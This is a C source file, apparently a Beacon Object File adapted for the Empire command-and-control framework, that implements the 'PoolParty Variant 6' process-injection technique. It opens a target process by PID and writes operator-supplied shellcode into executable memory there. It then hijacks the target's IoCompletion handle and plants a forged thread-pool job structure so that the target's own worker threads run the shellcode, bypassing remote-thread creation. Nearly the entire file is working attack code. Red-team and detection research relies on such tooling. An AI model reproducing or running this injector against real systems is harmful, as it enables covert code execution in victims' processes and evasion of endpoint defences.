/*
 * poolparty_v6.c — PoolParty Variant 6: TP_JOB notification callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Creates a named Job Object, allocates a FULL_TP_JOB with the
 * shellcode as the callback via TpAllocJobNotification, writes the FULL_TP_JOB
 * into the target process, then associates the Job with the target's
 * IoCompletion port and assigns the current process to the Job to queue the
 * notification packet — no CreateRemoteThread / NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateJobObjectW(LPSECURITY_ATTRIBUTES, LPCWSTR);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$AssignProcessToJobObject(HANDLE, HANDLE);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$SetInformationJobObject(
    HANDLE, JOBOBJECTINFOCLASS, LPVOID, DWORD);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);

/* Undocumented NTDLL internal: allocates a FULL_TP_JOB with the given callback */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$TpAllocJobNotification(
    PVOID*  JobReturn,      /* PFULL_TP_JOB* */
    HANDLE  HJob,
    PVOID   Callback,
    PVOID   Context,
    PVOID   CallbackEnviron);   /* PTP_CALLBACK_ENVIRON — nullable */

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* TP_TASK / TP_DIRECT / FULL_TP_JOB structures */
typedef struct _TP_TASK_CALLBACKS_V6 {
    void* ExecuteCallback;
    void* Unposted;
} TP_TASK_CALLBACKS_V6;

typedef struct _TP_TASK_V6 {
    TP_TASK_CALLBACKS_V6* Callbacks;
    UINT32 NumaNode;
    UINT8  IdealProcessor;
    char   Padding[3];
    LIST_ENTRY ListEntry;
} TP_TASK_V6;

typedef struct _TP_DIRECT_V6 {
    TP_TASK_V6  Task;
    UINT64      Lock;
    LIST_ENTRY  IoCompletionInformationList;
    void*       Callback;
    UINT32      NumaNode;
    UINT8       IdealProcessor;
    char        Padding[3];
} TP_DIRECT_V6;

/* Minimal TPP helpers used by FULL_TP_JOB */
typedef struct _TPP_REFCOUNT_V6        { volatile INT32 Refcount; } TPP_REFCOUNT_V6;
typedef struct _TPP_PH_LINKS_V6        { LIST_ENTRY Siblings; LIST_ENTRY Children; INT64 Key; } TPP_PH_LINKS_V6;
typedef struct _TPP_ITE_WAITER_V6      { struct _TPP_ITE_WAITER_V6* Next; void* ThreadId; } TPP_ITE_WAITER_V6;
typedef struct _TPP_ITE_V6             { TPP_ITE_WAITER_V6* First; } TPP_ITE_V6;
typedef struct _TPP_FLAGS_COUNT_V6     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT_V6;
typedef struct _TPP_BARRIER_V6         { volatile TPP_FLAGS_COUNT_V6 Ptr; RTL_SRWLOCK WaitLock; TPP_ITE_V6 WaitList; } TPP_BARRIER_V6;
typedef struct _TPP_CALLER_V6          { void* ReturnAddress; } TPP_CALLER_V6;
typedef struct _TP_CLEANUP_GROUP_V6    {
    TPP_REFCOUNT_V6 Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER_V6 Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP_V6;

typedef struct _TPP_CLEANUP_GROUP_MEMBER_V6 {
    TPP_REFCOUNT_V6       Refcount;
    long                  Padding_233;
    const void*           VFuncs;
    TP_CLEANUP_GROUP_V6*  CleanupGroup;
    void*                 CleanupGroupCancelCallback;
    void*                 FinalizationCallback;
    LIST_ENTRY            CleanupGroupMemberLinks;
    TPP_BARRIER_V6        CallbackBarrier;
    void*                 Callback;
    void*                 Context;
    void*                 ActivationContext;
    void*                 SubProcessTag;
    GUID                  ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*                 RaceDll;
    void*                 Pool;
    LIST_ENTRY            PoolObjectLinks;
    volatile INT32        Flags;
    long                  Padding_234;
    TPP_CALLER_V6         AllocCaller;
    TPP_CALLER_V6         ReleaseCaller;
    INT32                 CallbackPriority;
    INT32                 __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER_V6;

typedef struct _FULL_TP_JOB_V6 {
    TP_DIRECT_V6                  Direct;
    TPP_CLEANUP_GROUP_MEMBER_V6   CleanupGroupMember;
    void*                         JobHandle;
    union {
        volatile INT64 CompletionState;
        INT64          Rundown : 1;
        INT64          CompletionCount : 63;
    };
    RTL_SRWLOCK                   RundownLock;
} FULL_TP_JOB_V6, *PFULL_TP_JOB_V6;

/* JOBOBJECT_ASSOCIATE_COMPLETION_PORT layout */
typedef struct _JOBOBJECT_ASSOC_V6 {
    PVOID  CompletionKey;
    HANDLE CompletionPort;
} JOBOBJECT_ASSOC_V6;

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName_v6(HANDLE hProcess, const wchar_t* targetType,
                                        int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaTPJob: implements PoolParty Variant 6.
 *
 * Adapted from RemoteTpJobInsertion::SetupExecution().
 *
 * 1. Create a named Job Object.
 * 2. Allocate a local FULL_TP_JOB with the shellcode as the callback via
 *    TpAllocJobNotification (undocumented NTDLL internal).
 * 3. Write the FULL_TP_JOB into the target process.
 * 4. Associate the Job with the target's IoCompletion port:
 *    a. First zero out any existing completion port info (Win requirement).
 *    b. Then set CompletionKey = remote FULL_TP_JOB, CompletionPort = target's IoCompletion.
 * 5. Assign the current process to the Job to queue the notification packet.
 */
static BOOL InjectViaTPJob(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen;
    NTSTATUS status;

    /* Step 1: Hijack the target's IoCompletion handle */
    wchar_t ioType[13] = { L'I',L'o',L'C',L'o',L'm',L'p',L'l',L'e',
                           L't',L'i',L'o',L'n',L'\0' };
    HANDLE hIoCompletion = HijackHandleByTypeName_v6(
        hProcess, ioType, 12, IO_COMPLETION_ALL_ACCESS);
    if (!hIoCompletion) return FALSE;

    /* Step 2: Create a named Job Object */
    wchar_t jobName[] = {
        L'\\',L'B',L'a',L's',L'e',L'N',L'a',L'm',L'e',L'd',L'O',
        L'b',L'j',L'e',L'c',L't',L's',L'\\',L'P',L'o',L'o',L'l',
        L'P',L'a',L'r',L't',L'y',L'J',L'o',L'b',L'6',L'\0'
    };
    HANDLE hJob = KERNEL32$CreateJobObjectW(NULL, jobName);
    if (!hJob) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateJobObjectW failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created job object\n");

    /* Step 3: Allocate local FULL_TP_JOB with shellcode callback */
    /* TpAllocJobNotification allocates from NT pool heap; no free API — persists for beacon lifetime (accepted BOF limitation) */
    PFULL_TP_JOB_V6 pTpJob = NULL;
    status = NTDLL$TpAllocJobNotification(
        (PVOID*)&pTpJob,
        hJob,
        pShellcode,     /* callback */
        NULL,           /* context  */
        NULL);          /* callback environ */
    if (!NT_SUCCESS(status) || !pTpJob) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] TpAllocJobNotification failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* Ensure CleanupGroupMember.Callback is set to the shellcode */
    pTpJob->CleanupGroupMember.Callback = pShellcode;

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created TP_JOB structure associated with shellcode\n");

    /* Step 4: Allocate and write FULL_TP_JOB into target process */
    PFULL_TP_JOB_V6 pRemoteJob = (PFULL_TP_JOB_V6)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_JOB_V6),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteJob) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_JOB) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_JOB in target at %p\n", pRemoteJob);

    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteJob, pTpJob, sizeof(FULL_TP_JOB_V6), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_JOB) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteJob, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_JOB to target process\n");

    /* Step 5: Zero out the Job's completion port info first (Win requirement:
     * SetInformationJobObject doesn't allow directly overwriting it). */
    JOBOBJECT_ASSOC_V6 assocZero;
    assocZero.CompletionKey  = NULL;
    assocZero.CompletionPort = NULL;

    if (!KERNEL32$SetInformationJobObject(
            hJob,
            JobObjectAssociateCompletionPortInformation,
            &assocZero,
            (DWORD)sizeof(assocZero))) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] SetInformationJobObject(zero) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteJob, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* Step 6: Associate Job with target's IoCompletion port.
     * CompletionKey = remote FULL_TP_JOB address. */
    JOBOBJECT_ASSOC_V6 assoc;
    assoc.CompletionKey  = pRemoteJob;
    assoc.CompletionPort = hIoCompletion;

    if (!KERNEL32$SetInformationJobObject(
            hJob,
            JobObjectAssociateCompletionPortInformation,
            &assoc,
            (DWORD)sizeof(assoc))) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] SetInformationJobObject(assoc) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteJob, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Associated job with target IoCompletion port (Key=%p)\n",
        pRemoteJob);

    /* Step 7: Assign current process to the Job to queue the completion packet.
     * This triggers the worker factory to dequeue and dispatch to our shellcode. */
    if (!KERNEL32$AssignProcessToJobObject(hJob, KERNEL32$GetCurrentProcess())) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] AssignProcessToJobObject failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteJob, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hJob);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Assigned current process to job — TP_JOB packet queued\n");

    KERNEL32$CloseHandle(hJob);
    KERNEL32$CloseHandle(hIoCompletion);

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 6: trigger execution via TP_JOB notification callback */
    if (!InjectViaTPJob(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_JOB injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v6 (TP_JOB): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
